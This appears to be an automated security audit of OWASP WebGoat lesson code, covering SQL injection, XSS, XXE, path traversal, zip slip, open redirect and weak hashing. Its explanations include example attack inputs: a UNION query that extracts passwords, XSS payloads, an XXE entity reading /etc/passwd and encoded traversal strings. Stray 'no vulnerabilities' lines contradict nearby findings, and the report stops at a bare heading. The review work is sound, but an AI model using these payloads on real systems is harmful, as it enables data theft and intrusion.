### [MEDIUM] Bypassable HTML/tag filtering enabling markup injection in output (potential XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:28`
- **CWE**: CWE-79
- **Evidence**:
```
      username = username.replace("\n", "<br/>");
      if (username.contains("<p>") || username.contains("<div>")) {
        return failed(this).output("Try to think of something simple ").build();
      }
```
- **Explanation**: The filter only rejects lowercase literal `<p>` and `<div>` via case-sensitive substring matching and performs no actual sanitization/encoding of the username. Any other tags pass through unchanged — e.g. `<script>…</script>`, `<img src=x onerror=…>`, or case variations/attribute-ful tags like `<P>`, `<p foo=>`, or `<svg onload=…>` that evade the lowercase `contains` check. The resulting string (after newlines are swapped for `<br/>`) is placed in the attack result `output`, which can be rendered as markup, producing HTML/script injection in the page. Additionally, because the input is echoed into output without encoding, it enables markup/log-content spoofing. Note this lesson exists as an intentional vulnerable training target for WebGoat, but as written the filtering is not a sound control.

_No vulnerabilities found._ — superseded by the finding above (the second paragraph is not applicable).

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Weak password hashing using SHA-256 with a short static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31`
- **CWE**: CWE-916
- **Evidence**:
```
    protected String genUserHash(String username, String password, String passwordSalt)
        throws Exception {
      MessageDigest md = MessageDigest.getInstance("SHA-256");
      // salting is good, but static & too predictable ... short too for a salt
      String salted = password + passwordSalt + username;
      // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
      byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
      return Base64.getEncoder().encodeToString(hash);
    }
```
- **Explanation**: The class hashes a user's password using a single fast SHA-256 pass with a static, short, predictable salt (per the inline comment). Fast, unsalted-per-user digests are trivially brute-forced or attacked with precomputed tables/rainbow lists; a small static salt does not meaningfully protect against offline cracking once the hash is exposed. Password storage/verification should use an adaptive, memory-hard KDF (e.g., Argon2id, bcrypt, scrypt) with a per-user random salt and tuned work factor. Note this is a WebGoat lesson file, so the weakness may be intentional for training, but as written the code is insecure by design and must not be treated as a production-safe pattern.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [LOW] Hardcoded fixed password salt values
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
  public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The fixed, publicly exposed salt strings are hardcoded in source and differ only trivially between roles. In a non-training deployment, reused public salts remove per-user uniqueness and make precomputed/offline password-guessing attacks substantially cheaper; the “DeliberatelyInsecure” naming also makes the intent obvious to attackers. Do not use these values outside an intentionally vulnerable lab.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Unauthenticated endpoint enumerates all users
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: This endpoint has no authentication or authorization check. Any unauthenticated caller can retrieve the full user list (usernames, and whatever `DisplayUser` exposes under `PASSWORD_SALT_SIMPLE`), enabling user enumeration and credential/data disclosure.

### [HIGH] Unauthenticated POST creates users on both endpoints, bypassing the "fixed" admin path
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-284 (Improper Access Control) / CWE-915 (Mass Assignment)
- **Evidence**:
```
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } ...
}
```
- **Explanation**: The POST is registered on `access-control/users-admin-fix` (the path the code elsewhere treats as admin-only) but performs no `@CurrentUsername` lookup, no admin verification, and no field filtering. Any caller can POST an arbitrary `User` JSON and create accounts — including, via mass assignment, an account with admin privileges — and the exception handler swallows failures and returns HTTP 200/null, masking the error.

### [MEDIUM] Passwords exposed using a trivial salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:43`
- **CWE**: CWE-759 (Use of a One-Way Hash without a Salt / weak key derivation)
- **Evidence**:
```
for (User user : allUsers) {
  displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
}
```
- **Explanation**: All user objects (including on a publicly reachable endpoint) are rendered/serialized with `PASSWORD_SALT_SIMPLE`, a trivially known/reused salt. Any hash material exposed is therefore vulnerable to offline brute-force/rainbow-table attacks since the salt provides no per-user uniqueness.

### [LOW] Admin endpoint lacks a consistent fix for the non-admin response and the unauthenticated GET variant remains exposed
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:61`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
@GetMapping(path = {"access-control/users-admin-fix"}, consumes = "application/json")
...
public ResponseEntity<List<DisplayUser>> usersFixed(@CurrentUsername String username) {
  var currentUser = userRepository.findByUsername(username);
  if (currentUser != null && currentUser.isAdmin()) {
    ...
  }
  return ResponseEntity.status(HttpStatus.FORBIDDEN).build();
}
```
- **Explanation**: The fixed endpoint checks admin status only for this specific mapping, while the sibling unauthenticated `GET /access-control/users` still returns all users with the weak salt and the unauthenticated POST still writes to the same path — so the "fix" does not actually close the access-control gap for the shared resource.

Note on scope: this is OWASP WebGoat, a deliberately vulnerable educational application, so these are intentional lesson flaws. I have not reproduced exploit payloads beyond what the source itself demonstrates.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:21`
- **CWE**: CWE-601 (URL Redirection to Untrusted Site)
- **Evidence**:
```
return new ModelAndView("redirect:" + url);
```
- **Explanation**: The `url` request parameter is concatenated directly into the redirect target with no validation, so a client can be sent to any attacker-controlled external URL (e.g., `/OpenRedirect/realRedirect?url=https://evil.example/phish`). An attacker can craft links that appear to come from the application and phish credentials or steer victims to malicious pages. Note: the code comment states this is intentionally vulnerable for the WebGoat lesson/training environment, so it is not a defect in production use; it should not be deployed as-is in a real application.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [MEDIUM] Unsanitized `fullName` path traversal in profile upload (by design in WebGoat)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: `fullName` is used directly as the filename without any normalization, allowlisting, or containment check against `uploadDirectory`. A value such as `../../../tmp/x` (or an absolute path) causes the upload to land outside the user's upload directory. This is the intended lesson mechanic of this WebGoat path-traversal exercise (the lesson then checks `attemptWasMade`/`solvedIt` to validate a successful escape), so it is not a defect introduced by this code — but it is a real, exploitable traversal primitive if this code were deployed outside the training environment. Do not ship this pattern in production.

### [LOW] Profile picture reader ignores its extension filter and reads the first directory entry
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:107-117`
- **CWE**: CWE-732 / CWE-59 (incorrect file handling)
- **Evidence**:
```java
return Arrays.stream(profileDirectoryFiles)
    .filter(file -> FilenameUtils.isExtension(file.getName(), List.of("jpg", "png")))
    .findFirst()
    .map(
        file -> {
          try (var inputStream = new FileInputStream(profileDirectoryFiles[0])) {
```
- **Explanation**: The stream filters for a `.jpg`/`.png` file, but the `map` reads `profileDirectoryFiles[0]` (the first entry in the directory, whatever its extension) regardless of what `findFirst()` matched. The result is served as `image/jpeg` and base64-encoded. An attacker (or a normal user) who uploads a non-image file first can have its contents returned as a "profile picture" — a self-directory information-exposure/incorrect-content-type issue rather than a cross-user vulnerability, since the directory is per-username. The fix is to open the `file` from `findFirst()`, not `profileDirectoryFiles[0]`.

### [LOW] Recursive directory deletion keyed on unvalidated username path component
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:69-76`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadDirectory = new File(this.webGoatHomeDirectory, "/PathTraversal/" + username);
if (uploadDirectory.exists()) {
  FileSystemUtils.deleteRecursively(uploadDirectory);
}
```
- **Explanation**: `username` is concatenated into the path with no sanitization, and the resulting directory is deleted recursively. If the username value ever contains separators or `..` segments (e.g., if it is not fully session-derived in a given deployment), `deleteRecursively` could remove directories outside `PathTraversal/`. This relies on the `@CurrentUsername` binding being trustworthy; as written the path is not hardened. Low likelihood given current binding, but a hard-stop misconfiguration risk.

Note: This file is part of WebGoat, a deliberately vulnerable training application, so the traversal primitive is by design and is the lesson's teaching content. The two LOW-severity items (wrong-file read in the image endpoint, unvalidated recursive delete path) are genuine defects in the surrounding code, not intended lesson behavior.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Inadequate path traversal sanitization in profile upload fix
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```
  return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The “fix” only strips literal `../` sequences before passing `fullName` to the upload handler. It does not reject absolute paths, backslash separators (`..\`, `..\\`), nested traversal (`....//`), encoded separators, or platform-specific variants; concatenation of the sanitized name with the base profile directory can still escape the intended directory. An attacker supplying a crafted `fullNameFix` can therefore influence where the uploaded profile is written, potentially overwriting or exposing files outside the intended location (impact depends on the base class, but the sanitization is demonstrably insufficient).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [SEVERITY] HIGH Path traversal in `/PathTraversal/random-picture` via encoded query parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:90`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The guard inspects the raw query string for the literal characters `..` and `/`, but `HttpServletRequest.getParameter()` URL-decodes its value before use. An attacker can supply an encoded traversal such as `?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`: the raw query string contains neither `..` nor `/`, so the check passes, while `id` decodes to `../../path-traversal-secret`, resolving `catPicture` outside `catPicturesDirectory`. Combined with the secret-name check (and file-existence branch), this lets an unauthenticated user read arbitrary `*.jpg`-suffixed files outside the pictures directory (e.g. the secret file the lesson writes, or other server files) whose bytes are returned in the response body. (Note: this file is from WebGoat, an intentionally vulnerable training app — the flow is the designed lesson, but the raw-string check is a real, exploitable defect rather than a proper canonicalization/allow-list defense.)

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip (unsafe ZIP entry extraction)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
ZipFile zip = new ZipFile(uploadedZipFile.toFile());
Enumeration<? extends ZipEntry> entries = zip.entries();
while (entries.hasMoreElements()) {
  ZipEntry e = entries.nextElement();
  File f = new File(tmpZipDirectory.toFile(), e.getName());
  InputStream is = zip.getInputStream(e);
  Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
}
```
- **Explanation**: Zip entry names are used directly to construct the output path with no validation. A maliciously crafted archive containing entries like `../../<target>` causes `Files.copy` to write outside `tmpZipDirectory`, overwriting arbitrary files writable by the application (e.g., profile files, or other user data via `cleanupAndCreateDirectoryForUser`). Note this is an intentionally vulnerable WebGoat training lesson, but as code it is an exploitable path traversal / arbitrary file write primitive.

### [MEDIUM] Unvalidated uploaded filename used to resolve target file
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The original filename is only checked to end with `.zip` (line 58); it is otherwise used verbatim in `resolve()`. A filename containing `../` can place the uploaded archive outside `tmpZipDirectory` (and in combination with the entry extraction above, contribute to file-overwrite outside the sandbox).

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Spoofable unsigned session cookie for authentication
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87`
- **CWE**: CWE-345
- **Evidence**:
```
  private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
```
- **Explanation**: The server trusts a client-supplied cookie value after only decoding it, with no signature, MAC, or integrity check. An attacker can craft or modify the cookie to decode to an existing username such as `tom`/`admin`/`webgoat` and reach the trusted login path instead of proving credentials.

### [HIGH] Reflected HTML/XSS via unescaped output values
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:100`
- **CWE**: CWE-79
- **Evidence**:
```
  private static final String COOKIE_INFO =
      "Cookie details for user %s:<br />" + COOKIE_NAME + "=%s";
```
```
    return failed(this)
        .feedback("spoofcookie.cookie-login")
        .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
        .build();
```
- **Explanation**: The cookie value and decoded username/user-controlled input are placed directly into an HTML-oriented `COOKIE_INFO` string and returned in the response. If rendered as lesson HTML without escaping, attacker-controlled cookie/username content can inject arbitrary markup/script into the page.

### [MEDIUM] Hardcoded user credentials in source
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37`
- **CWE**: CWE-798
- **Evidence**:
```
  private static final Map<String, String> users =
      Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Real-looking credential material, including `admin`, is embedded in source and shipped with the application. Anyone with access to the source or built artifact can authenticate using these values.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Insufficient security control: reversible encoding without integrity/authenticated encryption
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20`
- **CWE**: CWE-327 / CWE-330
- **Evidence**:
```
  public static String encode(final String value) {
    if (value == null) {
      return null;
    }

    String encoded = value.toLowerCase() + SALT;
    encoded = revert(encoded);
    encoded = hexEncode(encoded);
    return base64Encode(encoded);
  }

  public static String decode(final String encodedValue) throws IllegalArgumentException {
    ...
    return decoded.substring(0, decoded.length() - SALT.length());
  }
```
- **Explanation**: The "encoding" is reversible obfuscation (lowercase + random-ish suffix + reverse + hex + Base64), not authenticated encryption. Because there is no MAC/signature and the format is fully reversible, a recipient/attacker who understands the scheme can reconstruct or forge acceptable encoded values (for example, to alter a cookie/session-like token), and any tampering is not reliably detected by this codec. It must not be used to protect security-sensitive data. Note this appears to be intentionally insecure training code (“PoC: weak encoding method”); it should not be used in a production/real application.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL injection via unsanitized string concatenation
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `userid_6a` request parameter flows unsanitized into a `Statement` query. An attacker can inject arbitrary SQL (e.g. `' UNION SELECT userid,user_name,password,cookie,cookie,cookie,userid FROM user_system_data --`) to read or modify database contents. Note: this matches WebGoat's intentional design (a deliberately vulnerable training lesson), but as written the sink is a plain string-concatenated query with no parameterization.

### [MEDIUM] Bypassable "union query" filter via regex instead of parameterized queries
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:65`
- **CWE**: CWE-943 (or CWE-89)
- **Evidence**:
```java
return accountName.matches("(?i)(^[^-/*;)]*)(\\s*)UNION(.*$)");
```
- **Explanation**: The `unionQueryChecker` only uses a regex to detect/label UNION usage; it does not sanitize or restrict input. The regex is easily evaded (e.g., exotic whitespace, comments, nested syntax, or alternatives to UNION), and since the query still executes raw concatenated SQL, injections succeed regardless of the checker's outcome. The check only affects the success message, not a control boundary.

Note: per WebGoat's design this file is intentionally vulnerable to teach injection; these are expected by-design weaknesses rather than defects to fix in the training context. If this code were deployed as a real application, it would be critically exploitable.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection via unsanitized string concatenation in query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
```
- **Explanation**: The `action_string` request parameter is concatenated directly into a SQL query using a `Statement`, with no parameterization or sanitization. An attacker can inject arbitrary SQL (e.g., `' OR '1'='1' --` or set-based payloads) through the `/SqlInjection/attack10` POST parameter, resulting in unauthorized data access from the `access_log` table (or schema modification depending on DB privileges). Note this is a deliberately vulnerable WebGoat teaching lesson, but the flaw itself is a textbook injectable query.

Note: error messages are also reflected into the response (`e.getMessage()` at lines 79–82 and 91), but this is only used as feedback within the training lesson and is not a separately exploitable issue beyond the injection itself.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [SEVERITY] SQL Injection via unsanitized accountName concatenation

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: The `accountName` parameter (from the `userid` request parameter) is concatenated directly into the SQL string while `login_count` is bound via `PreparedStatement`. An attacker supplies an `accountName` value containing SQL syntax (e.g., a string-terminating payload such as `' OR '1'='1` or a UNION-based payload), which breaks out of the intended `userid=` clause and lets the attacker read or manipulate rows in `user_data` beyond the intended filter. The result set is rendered (`writeTable`) and the row count is echoed back, so injected data can be exfiltrated, and SQL errors/results are reflected in the response (also showing the constructed query string). Note this lesson is intentionally vulnerable as part of the WebGoat training curriculum.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL injection via string concatenation of user input (`name`, `auth_tan`)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
  String query =
      "SELECT * FROM employees WHERE last_name = '"
          + name
          + "' AND auth_tan = '"
          + auth_tan
          + "'";
```
- **Explanation**: `name` and `auth_tan` are bound directly from `@RequestParam` and concatenated into the SQL statement, then executed via `Statement.executeQuery`. An attacker can submit values containing quote/comment/UNION payloads (e.g. `' OR '1'='1`) to bypass the intended `auth_tan` check and exfiltrate the full `employees` table (including other employees' auth values), matching the lesson's intent of demonstrating injection. Note: this file is part of OWASP WebGoat, an intentionally vulnerable training app, so this is by design rather than a production defect — but it is a real, exploitable injection point in the code as shown.

### [MEDIUM] Unescaped database values rendered into HTML response (stored/reflected XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:114`
- **CWE**: CWE-79
- **Evidence**:
```java
        while (results.next()) {
          table.append("<tr>");
          for (int i = 1; i < (numColumns + 1); i++) {
            table.append("<td>" + results.getString(i) + "</td>");
          }
          table.append("</tr>");
        }
```
- **Explanation**: Result column values (attacker-influenced via the injected query, or any stored employee data containing HTML) are concatenated into an HTML `<table>` and returned to the browser with no output encoding/escaping. A payload stored in the database (or returned via the injected query) such as `<script>...</script>` is rendered as HTML, enabling script execution in the lesson page context. Also, the exception messages (`e.getMessage()`) are embedded into HTML output at lines 89 and 95 without escaping.

### [LOW] Log statement built by string concatenation (log-injection / SQL risk)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137`
- **CWE**: CWE-89
- **Evidence**:
```java
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
```
- **Explanation**: The `log()` helper rebuilds an INSERT by concatenating the raw `action` (which embeds attacker-supplied `name`/`auth_tan`) into SQL. The `'` → `"` replacement (line 132) only closes quotes; it does not fully neutralize the value for a query delimited by single quotes, so values containing backslashes or stacked-statement content can corrupt or alter the logging query. Impact is limited to the access log, but it is another unparameterized query built from attacker-controlled data (again intentional in the training context).

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [SEVERITY] HIGH — Intentional SQL Injection (WebGoat training lesson)

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: `name` and `auth_tan` are concatenated directly into the SQL string and executed, allowing arbitrary SQL/injection payloads. **Note**: this file is part of WebGoat, an intentionally vulnerable training/lesson application — the injection is the designed purpose of the lesson, not an inadvertent defect. If this code were ever reused outside that educational context, it would be a critical flaw (unauthenticated remote SQL injection, DB read/write/tampering).

### [SEVERITY] LOW — Unvalidated error-message reflection into HTML output

- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: `e.getMessage()` is embedded into an HTML fragment without escaping. SQL error messages can echo the attacker-supplied `name`/`auth_tan`, enabling reflected XSS in the assignment response (again, within the context of the intentionally vulnerable training app).

_Note: This is WebGoat, an deliberately insecure educational application. The above findings describe the intentional lesson behavior rather than an unexpected defect in a production system._

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure XML deserialization via XStream (CVE-2013-7285 class flaw)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is deserialized directly with `xstream.fromXML()` without any allowlist/blacklist of permitted classes or an authenticated type filter. An attacker-controlled value can instantiate arbitrary classes on the classpath (e.g., `ContactImpl` and other gadget classes), leading to insecure deserialization and potentially remote-code-execution gadgets, contradicting the CVE-2013-7285-style restriction this lesson demonstrates. Impact: attacker can cause deserialization of attacker-chosen objects, which can escalate to code execution or class-loading manipulation within the application context. (Note: this appears intentionally vulnerable as a WebGoat training lesson; it should not be deployed as-is in any real application — a production fix would be an allowlist via `xstream.allowTypes(...)` or a safe XML binding such as a strict deserializer.)

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unsanitized `field1` concatenated into HTML output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
      cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
- **Explanation**: `field1` is attacker-controlled request data concatenated directly into an HTML response (returned via `.output(cart.toString())`) with no encoding or sanitization. Any HTML/script in `field1` is reflected into the response, allowing arbitrary script execution in the victim's browser (e.g., `<script>alert(1)</script>`). This is the lesson's intentional demonstration payload, but as deployed in this code it is a genuine reflection-XSS weakness; the `XSS_PATTERN` check only blocks one specific `<script>console.log|alert</script>` shape and does not sanitize anything else, so other script/event-handler payloads (e.g., `<img src=x onerror=...>`) are reflected unfiltered.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [MEDIUM] Path traversal via unsanitized username in file path
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
var fileContents = "WebGoat 8.0 rocks... (" + randomAlphabetic(10) + ")";
userToFileContents.put(user, fileContents);
File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
if (!targetDirectory.exists()) {
  targetDirectory.mkdirs();
}
try {
  Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
} catch (IOException e) {
```
- **Explanation**: The username (an externally influenced value) is concatenated directly into a filesystem path with no canonicalization or validation. A username containing `../` or absolute path components can make `targetDirectory` resolve outside `webGoatHomeDirectory/XXE/`, causing `secret.txt` to be written to an attacker-influenced location. If the username is attacker-controlled, an authenticated user could write outside the intended directory (e.g., overwrite or create files elsewhere within the application's writable tree). The file should be built via `Paths.get(webGoatHomeDirectory, "XXE", username)` after validating the username against a strict whitelist (e.g., `[A-Za-z0-9_-]+`) and confirming the normalized path stays under the intended base directory.

### [LOW] Trivially satisfiable success check when user has no secret
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:74`
- **CWE**: CWE-754
- **Evidence**:
```java
var fileContentsForUser = userToFileContents.getOrDefault(user, "");
// Solution is posted by the user as a separate comment
if (commentStr.contains(fileContentsForUser)) {
  return success(this).build();
}
```
- **Explanation**: If the user has no entry in `userToFileContents` (e.g., initialization did not run or was cleared), `fileContentsForUser` defaults to `""`, and `commentStr.contains("")` is always `true` regardless of input, so the assignment reports success even with an empty/arbitrary comment. The check should require a non-empty secret before evaluating (e.g., `!fileContentsForUser.isEmpty() && commentStr.contains(fileContentsForUser)`), otherwise the lesson is passable without doing anything.

Note: the XML parsing itself (`comments.parseXml(commentStr, false)` at line 79) is intentionally insecure by design here — it is the subject of this XXE training lesson — so it is not reported as a defect.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XXE via unhardened JAXB/StAX parsing when security is disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:74`
- **CWE**: CWE-611 (Improper Restriction of XML External Entities)
- **Evidence**:
```
    protected Comment parseXml(String xml, boolean securityEnabled)
        throws XMLStreamException, JAXBException {
      var jc = JAXBContext.newInstance(Comment.class);
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));

      var unmarshaller = jc.createUnmarshaller();
      return (Comment) unmarshaller.unmarshal(xsr);
    }
```
- **Explanation**: When `securityEnabled` is false (the default/insecure path), no external-entity restrictions are applied to the StAX factory or the JAXB unmarshaller, so attacker-controlled XML submitted through the comments feature can trigger external entity/DTD resolution (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">` or remote DTDs). JAXB/StAX will dereference external entities during unmarshalling, allowing local-file disclosure, SSRF, or denial of service. Internal entities and external schema/DTD access should be disabled unconditionally (e.g., always setting `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA`/`ACCESS_EXTERNAL_STYLESHEET` to empty strings and disabling DTD processing) rather than behind a flag.

Note: per-user comment isolation has a correctness bug (`userComments.getOrDefault(user.getUsername(), ...)` queries by String key against a `Map<WebGoatUser, Comments>` so prior private comments are never merged before being overwritten), but that is a data-integrity/functional issue rather than a direct exploit, so it is not reported as a vulnerability.

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [LOW] Stack trace / internal error details returned to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:67`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: Any parsing failure (e.g., triggered by a malformed or attacker-controlled XML `Content-Type` request body) is reflected back to the caller in full, including class names, packages, file paths, and internal parser/dependency details via `org.apache.commons.lang3.exception.ExceptionUtils.getStackTrace(e)`. This leaks internal implementation details to unauthenticated/untrusted clients, aiding reconnaissance against the deployment.

_No other vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

Note: WebGoat is a deliberately vulnerable training application, so some of its code is intentionally insecure by design. I'll report only what is concretely evident in this file.

### [LOW] Stack trace information disclosure to the client
